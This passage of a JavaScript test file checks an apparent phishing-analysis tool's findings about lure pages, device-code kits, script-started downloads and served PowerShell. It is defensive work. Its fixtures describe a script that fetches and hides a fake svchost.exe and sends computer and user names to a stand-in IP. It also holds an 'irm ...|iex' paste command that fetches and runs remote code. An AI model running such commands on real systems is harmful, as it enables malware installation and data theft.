  const run = (extra) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: u, disposition: 'initial' }), at('did-navigate', { url: u, http_response_code: 200 }), at('script-payload-served', Object.assign({ url: u, mime_type: 'text/plain', language: 'PowerShell', obfuscated: true, signals: ['type accelerators', 'the format operator building strings', 'backtick-broken names'], byte_length: 559094, artifact_id: 'A1', is_page: true }, extra || {}))]; evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PS' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const a = run(); const f = a.find((o) => o.id === 'script-payload-served'); assert.ok(f && f.weight === 'high' && f.title === '203.0.113.9 served an obfuscated PowerShell script as the page (546 KB)', JSON.stringify(a.map((o) => [o.id, o.weight, o.title]))); assert.match(f.detail, /format operator/); assert.match(f.detail, /ran nothing|was not run/); assert.ok(model.verdictOf(a).tags.some((t) => t.label === 'PowerShell script served'), model.verdictOf(a).tags.map((t) => t.label).join(', '));
  const b = run({ obfuscated: false, is_page: false, url: 'https://files.example/next.ps1', byte_length: 900 }).find((o) => o.id === 'script-payload-fetched'); assert.ok(b && b.weight === 'notable' && b.title === 'A response from files.example is a PowerShell script (900 bytes)', JSON.stringify(b && [b.weight, b.title])); }
console.log('case-model a response that is a PowerShell script ok');
// What began a download is told (which part of the page did it); a file
// that a bare IP address answered with is not a "clear" case; a device-code kit on a blob: page that opens the provider's step in a
// window of its own is named by its site; and a served PowerShell script is told by what its text does.
{ const t0 = Date.UTC(2026, 11, 9, 17, 7, 0); let k = 0; const P = 'https://files.lure-site.example/'; const F = P + 'd/Setup.exe';
  const at = (type, extra) => Object.assign({ event_id: 'DL' + (++k), type: type, timestamp_utc: new Date(t0 + k * 400).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const run = (open, list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: open, disposition: 'initial' }), at('analyst-navigation', { url: open })].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'DL' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const nav = () => at('did-navigate', { url: P, http_response_code: 200 });
  const blocked = (extra) => at('download-blocked', Object.assign({ url: F, filename: 'Setup.exe', suggested_filename: 'Setup.exe', mime_type: 'application/octet-stream', total_bytes: 755552, url_chain: [F], has_user_gesture: false, reason: 'case-policy-block-downloads' }, extra || {}));
  const exe = (list) => list.find((o) => o.id === 'executable-like-download');
  // (a) the page's script moved the tab to the file (location.href set from a timer after load)
  const a = exe(run(P, () => [nav(), at('network-request', { url: F, method: 'GET', request_id: 'R9', resource_type: 'Document', initiator: { type: 'script', stack: { callFrames: [{ functionName: 'downloadFile', lineNumber: 79, columnNumber: 25, scriptId: '12', url: P }] } } }), at('download-will-begin', { url: F, suggested_filename: 'Setup.exe' }), blocked()]));
  assert.ok(a && /started by the page’s own script: its function downloadFile \(line 80 of https:\/\/files\.lure-site\.example\/\) moved the tab to the file/.test(a.detail) && /no click was recorded in the tab before it/.test(a.detail), JSON.stringify(a && a.detail));
  // (b) the page's script made a link to the file and pressed it (a hidden link with the download attribute, then click())
  const b = exe(run(P, () => [nav(), at('click', { is_trusted: false, button: 0, x: 0, y: 0, target: { tag: 'A', selector: 'a', text: '', link: { href: F, same_element: true }, attributes: { href: './d/Setup.exe' }, accessible_name: '', coordinates: { x: 0, y: 0, width: 0, height: 0 } } }), at('download-will-begin', { url: F, suggested_filename: 'Setup.exe' }), blocked()]));
  assert.ok(b && /started by the page’s own script: it pressed a link of its own to the file, a link that was not drawn \(0 by 0 px\)/.test(b.detail) && /no click was recorded in the tab before it/.test(b.detail), JSON.stringify(b && b.detail));
  // (c) the analyst pressed a link to the file: that is said, and nothing is laid on the page's script
  const c = exe(run(P, () => [nav(), at('click', { is_trusted: true, button: 0, x: 300, y: 200, target: { tag: 'A', text: 'Download now', link: { href: F, same_element: true }, attributes: { href: './d/Setup.exe' }, coordinates: { x: 250, y: 190, width: 120, height: 30 } } }), blocked({ has_user_gesture: true })]));
  assert.ok(c && /after a click on the link “Download now”/.test(c.detail) && !/own script|no click was recorded/.test(c.detail), JSON.stringify(c && c.detail));
  // (d) the address that was opened is itself the file, on a bare IP address: said, and the case is not left "clear"
  const U = 'http://203.0.113.9:5999/s';
  const d = run(U, () => [at('network-request', { url: U, page_url: 'about:blank', method: 'GET', request_id: 'R1', resource_type: 'Document', initiator: { type: 'other' } }), at('download-will-begin', { url: U, page_url: 'about:blank', suggested_filename: 's' }), at('download-blocked', { url: U, page_url: 'about:blank', filename: 's', suggested_filename: 's', mime_type: 'application/octet-stream', total_bytes: 4722, url_chain: [U], has_user_gesture: false, reason: 'case-policy-block-downloads' })]);
  const df = d.find((o) => o.id === 'file-download'); assert.ok(df && /the address that was opened answered with a file, not a page/.test(df.detail) && !/own script/.test(df.detail), JSON.stringify(df && df.detail));
  const ip = d.find((o) => o.id === 'navigation-to-ip-literal'); assert.ok(ip && ip.weight === 'notable' && /203\.0\.113\.9/.test(ip.title) && /answered with a file/.test(ip.detail), JSON.stringify(d.map((o) => [o.id, o.weight, o.title])));
  assert.equal(d.filter((o) => o.id === 'navigation-to-ip-literal').length, 1, 'said once');
  // (e) nothing in the recording tells how it began: nothing is said about it
  const e5 = exe(run(P, () => [nav(), blocked({ has_user_gesture: undefined })])); assert.ok(e5 && !/started by|after a click|address that was opened|no click was recorded/.test(e5.detail), JSON.stringify(e5 && e5.detail)); }
console.log('case-model what began a download ok');
{ const t0 = Date.UTC(2026, 11, 9, 17, 15, 0); let k = 0; const K = 'kit.lure-site.example'; const B = 'blob:https://' + K + '/1b1bad5a-405e-4c18-99ee-3072085d416f'; const D = 'https://microsoft.com/devicelogin';
  const at = (type, extra) => Object.assign({ event_id: 'DC' + (++k), type: type, timestamp_utc: new Date(t0 + k * 400).toISOString(), tab_id: 'TAB-2', page_url: B }, extra || {});
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'DC' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const step = () => at('network-request', { tab_id: 'TAB-3', page_url: 'about:blank', url: D, method: 'GET', request_id: 'M1', resource_type: 'Document', request_headers: { 'Upgrade-Insecure-Requests': '1' }, initiator: { type: 'other' } });
  const o = run(() => [at('did-navigate', { url: B, http_response_code: 200 }), at('lure-text-detected', { origin: 'https://' + K, frame: 'top', families: ['fake-captcha'], matches: [{ family: 'fake-captcha', text: 'Shared Document. pdf · 4 pages I\'m not a robot © Microsoft Corporation Protected' }], text_length: 398, text_source: 'displayed text', source: 'main-world-hook' }),
    at('network-request', { url: 'https://' + K + '/api/device/start', method: 'POST', request_id: 'A0', initiator: { type: 'script' } }), at('network-request', { url: 'https://' + K + '/api/device/status/836361', method: 'GET', request_id: 'A1' }), at('network-request', { url: 'https://' + K + '/api/device/status/836361', method: 'GET', request_id: 'A2' }), at('network-request', { url: 'https://' + K + '/api/device/status/836361', method: 'GET', request_id: 'A3' }),
    at('clipboard-write-attempt', { origin: 'https://' + K, operation: 'write', phase: 'attempt', method: 'navigator.clipboard.writeText', content_length: 9, classification: 'text', content_text: 'FZ5HRGSSR' }),
    at('page-window-open', { url: D, window_name: 'ML', window_features: ['width=500', 'height=600', 'resizable'], user_gesture: true }), at('tab-created', { tab_id: 'TAB-3', opener_tab_id: 'TAB-2', url: D, popup: true, disposition: 'new-window', page_url: '' }), step()]);
  const dc = o.find((x) => x.id === 'device-code-phishing'); assert.ok(dc && dc.weight === 'high' && dc.title === 'Device-code sign-in reached from ' + K, JSON.stringify(o.map((x) => [x.id, x.title])));
  assert.match(dc.detail, /^The page on kit\.lure-site\.example \(a blob: document, which a script of that site made\) opened the provider's genuine device sign-in step \(https:\/\/microsoft\.com\/devicelogin\) in a window of its own/); assert.match(dc.detail, /after polling kit\.lure-site\.example 3 time\(s\) for a status/); assert.match(dc.detail, /put the code “FZ5HRGSSR” on the clipboard/);
  const cap = o.find((x) => x.id === 'fake-captcha-lure'); assert.ok(cap && / on kit\.lure-site\.example$/.test(cap.title), 'a blob: page is named by its site: ' + JSON.stringify(cap && cap.title));
  assert.ok(!run(() => [at('analyst-navigation', { tab_id: 'TAB-3', page_url: 'about:blank', url: D }), step()]).some((x) => x.id === 'device-code-phishing'), 'the provider’s device step opened by the analyst, with no page behind it, is not a kit'); }
console.log('case-model a device-code kit on a blob: page ok');
{ const t0 = Date.UTC(2026, 11, 9, 17, 11, 0); let k = 0; const u = 'http://203.0.113.9/x'; const SV = 'svc' + 'host.exe'; const TMP = '$env:TEMP\\' + SV;
  const at = (type, extra) => Object.assign({ event_id: 'PA' + (++k), type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: u }, extra || {});
  const run = (url, actions, more) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('did-navigate', { url: url, page_url: url, http_response_code: 200 }), at('script-payload-served', Object.assign({ url: url, page_url: url, mime_type: 'text/plain', language: 'PowerShell', obfuscated: false, signals: ['a fetch', 'a start of a program'], byte_length: 352, is_page: true, artifact_id: 'A1', sha256: 'ab', actions: actions }, more || {}))]; evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'PA' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const full = { fetches: [{ url: 'http://203.0.113.9/nw.exe', saved_as: TMP }], runs: [{ target: TMP, arguments: '--bypass', hidden: true }], sends: [{ url: 'http://203.0.113.9/hit', values: ['computer name', 'user name'] }], system_name: SV };
  const o = run(u, full); const f = o.find((x) => x.id === 'script-payload-served'); assert.ok(f && f.weight === 'high' && f.title === '203.0.113.9 served a PowerShell script as the page that fetches a file and runs it (352 bytes)', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.ok(f.detail.indexOf('Read from the script’s text (the script was not run): it fetches http://203.0.113.9/nw.exe and saves it as ' + TMP + ', a name Windows uses for one of its own programs; it starts ' + TMP + ' with “--bypass” in a hidden window; it sends the computer name and the user name to http://203.0.113.9/hit.') === 0, f.detail);
  const n = run('https://tools.site.example/install.ps1', { fetches: [{ url: 'https://tools.site.example/app.zip', saved_as: 'app.zip' }], runs: [{ target: '.\\setup.exe' }] }); const nf = n.find((x) => x.id === 'script-payload-fetched'); assert.ok(nf && nf.weight === 'notable' && /that fetches a file and runs it/.test(nf.title) && !n.some((x) => x.id === 'script-payload-served'), 'fetch and run with none of the other signs stays notable: ' + JSON.stringify(n.map((x) => [x.id, x.weight, x.title])));
  const code = run('https://tools.site.example/a.txt', { fetches: [{ url: 'https://other.site.example/b.ps1', run_as_code: true }] }).find((x) => /^script-payload/.test(x.id)); assert.ok(code && /it fetches https:\/\/other\.site\.example\/b\.ps1 and runs what comes back as code/.test(code.detail) && /that fetches more code and runs it/.test(code.title), JSON.stringify(code && [code.title, code.detail]));
  const only = run('https://tools.site.example/c.txt', { fetches: [{ url: 'https://other.site.example/data.bin' }] }).find((x) => x.id === 'script-payload-fetched'); assert.ok(only && !/runs it/.test(only.title) && /it fetches https:\/\/other\.site\.example\/data\.bin\./.test(only.detail), JSON.stringify(only && [only.title, only.detail])); }
console.log('case-model what a served PowerShell script does ok');
// A click that came before a script-started download is told with its distance (a person pressed a bot check in a frame
// 4 s before the page's script moved the tab to its file: "no click" would have been untrue, and silence left the question open)
{ const t0 = Date.UTC(2026, 11, 9, 17, 8, 0); let k = 0; const P = 'https://files.lure-site.example/'; const F = P + 'd/Setup.exe';
  const at = (type, extra) => Object.assign({ event_id: 'DM' + (++k), type: type, timestamp_utc: new Date(t0 + k * 400).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('analyst-navigation', { url: P }), at('did-navigate', { url: P, http_response_code: 200 }), at('click', { frame: 'subframe', is_trusted: true, button: 0, x: 270, y: 32, target: { tag: 'BODY', text: '' } }),
    at('network-request', { url: F, method: 'GET', request_id: 'R9', resource_type: 'Document', initiator: { type: 'script', stack: { callFrames: [{ functionName: 'downloadFile', lineNumber: 79, columnNumber: 25, url: P }] } } }), at('download-will-begin', { url: F, suggested_filename: 'Setup.exe' }), at('download-blocked', { url: F, filename: 'Setup.exe', suggested_filename: 'Setup.exe', total_bytes: 755552, has_user_gesture: false, reason: 'case-policy-block-downloads' })];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'DM' }, events: evs, artifacts: [] }); const es = mm.events || evs; const f = model.deriveObservations(mm, es, model.extractIndicators(mm, es)).find((o) => o.id === 'executable-like-download');
  assert.ok(f && /moved the tab to the file; the last click in the tab came 1\.2 s before it, inside a frame of the page, not on a link to the file/.test(f.detail) && !/no click was recorded/.test(f.detail), JSON.stringify(f && f.detail)); }
console.log('case-model the click before a script-started download ok');
// The page's report of a click and the browser's report of the download are two sources, and their order in the journal
// is not fixed (in one recording the click on the page's own link was journaled 18 ms after the download it began). A click on a
// link to the file up to two seconds after the download event counts as well; a later one does not.
{ const t0 = Date.UTC(2026, 11, 9, 17, 55, 0); const P = 'https://files.lure-site.example/'; const F = P + 'd/Setup.exe';
  const run = (clickAfterMs) => { const mk = (ms, type, extra) => Object.assign({ event_id: 'DN' + ms, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
    const evs = [mk(0, 'session-start', { tab_id: undefined }), mk(100, 'analyst-navigation', { url: P }), mk(300, 'did-navigate', { url: P, http_response_code: 200 }), mk(3084, 'download-will-begin', { url: F, suggested_filename: 'Setup.exe' }), mk(3093, 'download-blocked', { url: F, filename: 'Setup.exe', suggested_filename: 'Setup.exe', total_bytes: 30, has_user_gesture: false, reason: 'case-policy-block-downloads' }),
      mk(3093 + clickAfterMs, 'click', { is_trusted: false, button: 0, x: 0, y: 0, target: { tag: 'A', text: '', link: { href: F, same_element: true }, attributes: { href: './d/Setup.exe' }, coordinates: { x: 0, y: 0, width: 0, height: 0 } } })];
    evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'DN' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)).find((o) => o.id === 'executable-like-download'); };
  const near = run(18); assert.ok(near && /it pressed a link of its own to the file, a link that was not drawn \(0 by 0 px\); no click was recorded in the tab before it/.test(near.detail), JSON.stringify(near && near.detail));
  const far = run(9000); assert.ok(far && !/pressed a link of its own/.test(far.detail), 'a click nine seconds after the download did not begin it: ' + JSON.stringify(far && far.detail)); }
console.log('case-model a click journaled just after its download ok');
// A page that moves the tab to another site by its own script (or a refresh), with no click, is a hop of the chain and
// is told. A lure on a free host was 185 bytes: one script line that replaced the address with a kit on another site, 0.7 s after
// load; the case said nothing of it (such a move was told only through a redirector or with a word for why in the address).
// Shapes from that case: frame-requested-navigation (reason scriptInitiated) and the request's initiator (line of the page).
{ const t0 = Date.UTC(2026, 11, 9, 18, 19, 0); let k = 0; const A = 'https://stub.lure-site.example/'; const B = 'https://kit.other-site.example/WExOGNhYS0/';
  const at = (type, extra) => Object.assign({ event_id: 'MV' + (++k), type: type, timestamp_utc: new Date(t0 + k * 200).toISOString(), tab_id: 'TAB-1', page_url: A }, extra || {});
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('tab-created', { url: A, disposition: 'initial' }), at('analyst-navigation', { url: A })].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'MV' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const nav = (url) => at('did-navigate', { url: url, page_url: url, http_response_code: 200 });
  const asked = (to, reason, from) => at('frame-requested-navigation', { page_url: from || A, frame_id: 'F1', url: to, reason: reason, disposition: 'currentTab' });
  const req = (to) => at('network-request', { url: to, method: 'GET', request_id: 'R' + k, resource_type: 'Document', initiator: { type: 'script', stack: { callFrames: [{ functionName: '', lineNumber: 5, columnNumber: 16, scriptId: '8', url: A }] } }, request_headers: { Referer: A } });
  const o = run(() => [nav(A), asked(B, 'scriptInitiated'), req(B), nav(B)]); const f = o.find((x) => x.id === 'tab-moved-by-page');
  assert.ok(f && f.weight === 'notable' && f.title === 'The page on stub.lure-site.example moved the tab to kit.other-site.example by its own script, without a click', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.match(f.detail, /^0\.2 s after the page of stub\.lure-site\.example had loaded, its script asked for https:\/\/kit\.other-site\.example\/WExOGNhYS0\/ \(line 6 of https:\/\/stub\.lure-site\.example\/\); no click or key of the analyst came between\./);
  assert.ok(model.verdictOf(o).tags.some((t) => t.label === 'tab moved to another site by the page'), model.verdictOf(o).tags.map((t) => t.label).join(', '));
  const m = run(() => [nav(A), asked(B, 'metaTagRefresh'), nav(B)]).find((x) => x.id === 'tab-moved-by-page'); assert.ok(m && /by a refresh tag of the page, without a click$/.test(m.title) && !/line \d/.test(m.detail), JSON.stringify(m && [m.title, m.detail]));
  const click = () => at('click', { is_trusted: true, button: 0, x: 10, y: 10, target: { tag: 'BUTTON', text: 'Continue', attributes: {} } });
  assert.ok(!run(() => [nav(A), click(), asked(B, 'scriptInitiated'), req(B), nav(B)]).some((x) => x.id === 'tab-moved-by-page'), 'a move that follows the analyst\u2019s click is the analyst\u2019s');
  assert.ok(!run(() => [nav(A), asked('https://login.lure-site.example/start', 'scriptInitiated'), nav('https://login.lure-site.example/start')]).some((x) => x.id === 'tab-moved-by-page'), 'a move within one site is not told');
  assert.ok(!run(() => [nav(A), asked('https://frames.other-site.example/widget', 'scriptInitiated')]).some((x) => x.id === 'tab-moved-by-page'), 'a frame that a script moves is not the tab');
  assert.ok(!run(() => [nav(A), nav(B)]).some((x) => x.id === 'tab-moved-by-page'), 'with no record of who asked for the move, nothing is laid on the page');
  const d = run(() => [nav(A), asked('https://href.li/?https://www.wikipedia.org/#devtools-detected', 'scriptInitiated'), nav('https://href.li/?https://www.wikipedia.org/#devtools-detected'), nav('https://www.wikipedia.org/#devtools-detected')]); assert.ok(d.some((x) => x.id === 'visit-sent-away') && !d.some((x) => x.id === 'tab-moved-by-page'), 'a move that a later change tells is told once: ' + JSON.stringify(d.map((x) => [x.id, x.title]))); }
console.log('case-model a tab moved to another site by the page ok');
// What a Cloudflare check that a page embeds told the page, from the tally of its messages by kind (journaled at capture
// from this round on). A kit page showed only such a check for five minutes; the case had no line saying that the check never let
// the visit through, and so that the kit's sign-in page is not in the recording.
{ const t0 = Date.UTC(2026, 11, 10, 9, 0, 0); let k = 0; const P = 'https://kit.lure-site.example/WExOGNhYS0/'; const CF = 'https://challenges.cloudflare.com';
  const at = (type, extra) => Object.assign({ event_id: 'CK' + (++k), type: type, timestamp_utc: new Date(t0 + k * 500).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const msg = (data, origin) => at('main-world-hook-event', { hook_event_name: 'cross-context-message', origin: origin || 'https://kit.lure-site.example', hook_data: Object.assign({ capability: 'messaging', via: 'window.postMessage', direction: 'received', origin: CF, source_relation: 'other-window', data_type: 'object', cross_origin: true }, data) });
  const run = (list) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('analyst-navigation', { url: P }), at('did-navigate', { url: P, http_response_code: 200 })].concat(list()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CK' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const first = () => msg({ count: 1, bytes: 90, coalesced: false, kind: 'cloudflare-challenge:init', sample: '{}' });
  const many = (kinds, more) => msg(Object.assign({ count: 443, bytes: 26241, coalesced: true, samples: [], kinds: kinds }, more || {}));
  const stuck = { 'cloudflare-challenge:food': 266, 'cloudflare-challenge:init': 88, 'cloudflare-challenge:requestExtraParams': 88, 'cloudflare-challenge:interactiveEnd': 1, 'other-thing:ping': 7 };
  const o = run(() => [first(), many({ 'cloudflare-challenge:food': 100, 'cloudflare-challenge:init': 30 }), many(stuck)]); const f = o.find((x) => x.id === 'cloudflare-check-no-token');
  assert.ok(f && f.weight === 'notable' && f.title === 'The Cloudflare check on kit.lure-site.example handed the page no token in this recording', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.match(f.detail, /^The check\u2019s frame told the page: food 266 times, init 88 times, requestExtraParams 88 times, interactiveEnd once; none of its messages was named complete or carried a token\./); assert.match(f.detail, /The check started over 88 times\./); assert.ok(!/ping/.test(f.detail), 'only the check\u2019s own messages are counted');
  assert.ok(model.verdictOf(o).tags.some((t) => t.label === 'bot check on the page not passed'), model.verdictOf(o).tags.map((t) => t.label).join(', ')); assert.ok(!o.some((x) => x.id === 'cloudflare-check-token'));
  const p = run(() => [first(), many({ 'cloudflare-challenge:food': 12, 'cloudflare-challenge:init': 1 }), many({ 'cloudflare-challenge:food': 14, 'cloudflare-challenge:init': 1, 'cloudflare-challenge:complete': 1 }, { tokens: 1 })]); const pf = p.find((x) => x.id === 'cloudflare-check-token');
  assert.ok(pf && pf.weight === 'info' && pf.title === 'The Cloudflare check on kit.lure-site.example handed the page a token' && /food 14 times, init once, complete once/.test(pf.detail) && !p.some((x) => x.id === 'cloudflare-check-no-token'), JSON.stringify(p.map((x) => [x.id, x.title, x.detail])));
  const one = run(() => [first(), msg({ count: 1, bytes: 300, coalesced: false, kind: 'cloudflare-challenge:complete', token_field: true, sample: '{}' })]); assert.ok(one.some((x) => x.id === 'cloudflare-check-token') && !one.some((x) => x.id === 'cloudflare-check-no-token'), 'a token among the first messages, which are journaled one by one, counts');
  const old = run(() => [msg({ count: 1, bytes: 75, coalesced: false, sample: '{"source":"cloudflare-challenge","widgetId":"mf9tz","event":"init"}' }), msg({ count: 332, bytes: 26241, coalesced: true, samples: ['{"source":"cloudflare-challenge","event":"food","seq":7}'] })]); assert.ok(!old.some((x) => /^cloudflare-check-/.test(x.id)), 'a case recorded before the tally existed says nothing either way: ' + JSON.stringify(old.map((x) => x.id)));
  const fake = run(() => [msg({ count: 9, bytes: 900, coalesced: true, samples: [], kinds: { 'cloudflare-challenge:init': 9 }, origin: 'https://frames.other-site.example' })]); assert.ok(!fake.some((x) => /^cloudflare-check-/.test(x.id)), 'messages that only carry the check\u2019s source name, from another origin, are not the check\u2019s'); }
console.log('case-model what an embedded Cloudflare check told the page ok');
// The no-token finding says how long the check had (a visit that ends a second after the check began says little)
{ const t0 = Date.UTC(2026, 11, 10, 9, 5, 0); const P = 'https://kit.lure-site.example/'; const mk = (ms, type, extra) => Object.assign({ event_id: 'CT' + ms, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const evs = [mk(0, 'session-start', { tab_id: undefined }), mk(100, 'analyst-navigation', { url: P }), mk(900, 'did-navigate', { url: P, http_response_code: 200 }), mk(20000, 'main-world-hook-event', { hook_event_name: 'cross-context-message', origin: 'https://kit.lure-site.example', hook_data: { direction: 'received', origin: 'https://challenges.cloudflare.com', count: 1, coalesced: false, kind: 'cloudflare-challenge:init' } }), mk(21300, 'did-navigate', { url: 'about:blank', http_response_code: -1 })];
  evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CT' }, events: evs, artifacts: [] }); const es = mm.events || evs; const f = model.deriveObservations(mm, es, model.extractIndicators(mm, es)).find((o) => o.id === 'cloudflare-check-no-token');
  assert.ok(f && /The check\u2019s first message came 1\.3 s before the last event of the recording\./.test(f.detail), JSON.stringify(f && f.detail)); }
console.log('case-model how long an embedded check had ok');
// A check whose frame was loaded and that told the page nothing before the recording ended is said too, but only in a
// recording whose hooks count message kinds (the hooks-ready event says so); in an older one the silence would not be evidence.
{ const t0 = Date.UTC(2026, 11, 10, 9, 10, 0); const P = 'https://kit.lure-site.example/'; const mk = (ms, type, extra) => Object.assign({ event_id: 'CQ' + ms, type: type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const run = (counted) => { const evs = [mk(0, 'session-start', { tab_id: undefined }), mk(100, 'analyst-navigation', { url: P }), mk(900, 'did-navigate', { url: P, http_response_code: 200 }), mk(1000, 'main-world-hook-event', { hook_event_name: 'main-world-hooks-ready', origin: 'https://kit.lure-site.example', hook_data: { capability: 'main-world-hooks', hooked: 24, hooks: counted ? { 'post-message': 'wrapped', 'message-kinds': 'counted' } : { 'post-message': 'wrapped' } } }),
      mk(39000, 'network-request', { url: 'https://challenges.cloudflare.com/cdn-cgi/challenge-platform/h/g/turnstile/f/av0/rch/4ookd/0x4AAAAAAA/auto/fbE/new/normal?lang=auto', method: 'GET', request_id: 'T1', resource_type: 'Document' }), mk(46400, 'did-navigate', { url: 'about:blank', http_response_code: -1 })];
    evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'CQ' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const f = run(true).find((o) => o.id === 'cloudflare-check-no-token'); assert.ok(f && f.title === 'The Cloudflare check on kit.lure-site.example handed the page no token in this recording' && /^The page loaded a Cloudflare check, and the check\u2019s frame told the page nothing: its frame was asked for 7\.4 s before the last event of the recording\./.test(f.detail), JSON.stringify(f && [f.title, f.detail]));
  assert.ok(!run(false).some((o) => /^cloudflare-check-/.test(o.id)), 'without the count of message kinds, a silent check is not evidence'); }
console.log('case-model a check that told the page nothing ok');
// The finding for words broken up in a page's markup (journaled at capture as words-broken-in-markup)
{ const t0 = Date.UTC(2026, 11, 10, 10, 0, 0); let k = 0; const P = 'https://kit.lure-site.example/WExOGNhYS0/'; const at = (type, extra) => Object.assign({ event_id: 'BW' + (++k), type: type, timestamp_utc: new Date(t0 + k * 300).toISOString(), tab_id: 'TAB-1', page_url: P }, extra || {});
  const run = (more) => { k = 0; const evs = [{ event_id: 'S', type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, at('analyst-navigation', { url: P }), at('did-navigate', { url: P, http_response_code: 200 })].concat(more()); evs.forEach((e, i) => { e.event_sequence = i; e._ms = Date.parse(e.timestamp_utc); }); const mm = model.buildCaseModel({ manifest: { case_id: 'BW' }, events: evs, artifacts: [] }); const es = mm.events || evs; return model.deriveObservations(mm, es, model.extractIndicators(mm, es)); };
  const ev1 = () => at('words-broken-in-markup', { kind: 'empty elements', count: 47, element: 'a', class_name: 'JUqwCArkvu', reads_as: 'Food and Drink Information Food Explore a variety of delicious food options', in_markup: 'Foo d a nd D rin k Inf orma tion Food Explo re a variety of delicious food opt ions', snapshot_reason: 'load', derived: true });
  const o = run(() => [ev1(), ev1()]); const f = o.filter((x) => x.id === 'words-broken-in-markup'); assert.ok(f.length === 1 && f[0].weight === 'notable' && f[0].title === 'The page on kit.lure-site.example breaks up words in its markup with 47 empty elements', JSON.stringify(o.map((x) => [x.id, x.weight, x.title])));
  assert.ok(f[0].detail.indexOf('Inside words the markup holds empty <a> elements of the class \u201cJUqwCArkvu\u201d. As written the text reads \u201cFoo d a nd D rin k Inf orma tion Food Explo re a variety of delicious food opt ions\u201d; with those elements taken out it reads \u201cFood and Drink Information Food Explore a variety of delicious food options\u201d.') === 0 && /Whether the page shows this text is not said by this finding\.$/.test(f[0].detail), f[0].detail);
  assert.ok(model.verdictOf(o).tags.some((t) => t.label === 'words broken up in the markup'), model.verdictOf(o).tags.map((t) => t.label).join(', '));
  const h = run(() => [at('words-broken-in-markup', { kind: 'hidden pieces of text', count: 50, element: 'span', class_name: '', reads_as: 'Verify your account', in_markup: 'Vexqrify yoxqur acxqcount' })]).find((x) => x.id === 'words-broken-in-markup'); assert.ok(h && /with 50 hidden pieces of text$/.test(h.title) && /^Inside words the markup holds short pieces of text that are styled not to show\./.test(h.detail), JSON.stringify(h && [h.title, h.detail])); }
console.log('case-model words broken up in markup ok');
// One copy that sets its text in two flavours is one write. A fake browser-update
// page pressed its own copy with the command as text/plain (54 characters) and the same command wrapped in a <span> as text/html (91
// characters). The journal names each flavour; the findings counted two writes and the window showed the HTML one as the command.
{ const t0 = Date.UTC(2026, 11, 10, 12, 42, 0); let k = 0; const P = 'https://update.lure-site.example/'; const CMD = 'irm https://stage.lure-site.example/cdn/sync/traffic?r=e837|iex'; const HTML = '<span style="white-space:pre">' + CMD + '</span>';
